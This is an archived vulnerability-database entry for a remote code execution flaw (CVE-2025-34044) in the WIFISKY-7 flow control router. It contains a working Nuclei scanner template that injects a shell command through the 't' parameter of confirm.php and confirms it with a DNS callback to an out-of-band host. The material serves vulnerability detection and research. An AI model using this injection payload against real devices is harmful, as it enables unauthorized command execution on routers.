---
title: 'wifisky7-rce: WIFISKY-7 Layer Flow Control Router - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: wifisky7
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/wifisky7-rce.yaml
biupoc_url: https://poc.biu.life/ti/h4pTWSDQcQK_2xJUCSnX0PoP0XdfCXEKpVRyPOOPzj6xdNise7xo15WiIpseMOpfZT9ot9xwxCz-Ny-uHA9BKej0xnE6O9TuqJ6p6luVTOWrgV1OkO1m21UgKIRtdA
references:
- https://vulncheck.com/advisories/wifisky-flow-control-router-rce
- https://nvd.nist.gov/vuln/detail/CVE-2025-34044
- https://s4e.io/tools/wifisky-7-layer-flow-control-router-remote-code-execution
- https://github.com/advisories/GHSA-h96j-wp68-r9rj
- https://cve.imfht.com/detail/CVE-2025-34044
- https://www.cvedetails.com/cve/CVE-2025-34044/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/wifisky7-rce.yaml
- https://cve.imfht.com/product/WIFISKY%207-layer%20flow%20control%20router?lang=en
- https://www.tenable.com/cve/CVE-2025-34044
- https://euvd.enisa.europa.eu/enisa/EUVD-2025-19210
---

# wifisky7-rce: WIFISKY-7 Layer Flow Control Router - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/h4pTWSDQcQK_2xJUCSnX0PoP0XdfCXEKpVRyPOOPzj6xdNise7xo15WiIpseMOpfZT9ot9xwxCz-Ny-uHA9BKej0xnE6O9TuqJ6p6luVTOWrgV1OkO1m21UgKIRtdA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wifisky7
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an RCE vulnerability in the confirm.php interface of WIFISKY-7 layer flow control router

## PoC

```yaml
id: wifisky7-rce

info:
  name: WIFISKY-7 Layer Flow Control Router - Remote Code Execution
  author: pussycat0x
  severity: high
  description: |
    There is an RCE vulnerability in the confirm.php interface of WIFISKY-7 layer flow control router
  reference:
    - https://github.com/wy876/POC/blob/main/WIFISKY-7%E5%B1%82%E6%B5%81%E6%8E%A7%E8%B7%AF%E7%94%B1%E5%99%A8confirm.php%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8RCE%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="WIFISKY 7层流控路由器"
  tags: wifisky,rce,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/notice/confirm.php?t=%3bping+-c+3+{{interactsh-url}}"

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "dns"

      - type: word
        part: header
        words:
          - "L7Engine"

      - type: status
        status:
          - 200
# digest: 4b0a004830460221009ab0da509a093236eb58aa579e1f70e4434af5731f5c6b6939281181cc0c4c640221008a5f19d5d788768651db4564bf3befd7753ade17193d7b323334c148251e0bdf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wifisky7-rce-wifisky-7-layer-flow-control-router-remote-code-execution.yaml`](../../pocs/2025/2025_wifisky7-rce-wifisky-7-layer-flow-control-router-remote-code-execution.yaml)


## 参考链接

- https://vulncheck.com/advisories/wifisky-flow-control-router-rce
- https://nvd.nist.gov/vuln/detail/CVE-2025-34044
- https://s4e.io/tools/wifisky-7-layer-flow-control-router-remote-code-execution
- https://github.com/advisories/GHSA-h96j-wp68-r9rj
- https://cve.imfht.com/detail/CVE-2025-34044
- https://www.cvedetails.com/cve/CVE-2025-34044/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/wifisky7-rce.yaml
- https://cve.imfht.com/product/WIFISKY%207-layer%20flow%20control%20router?lang=en
- https://www.tenable.com/cve/CVE-2025-34044
- https://euvd.enisa.europa.eu/enisa/EUVD-2025-19210
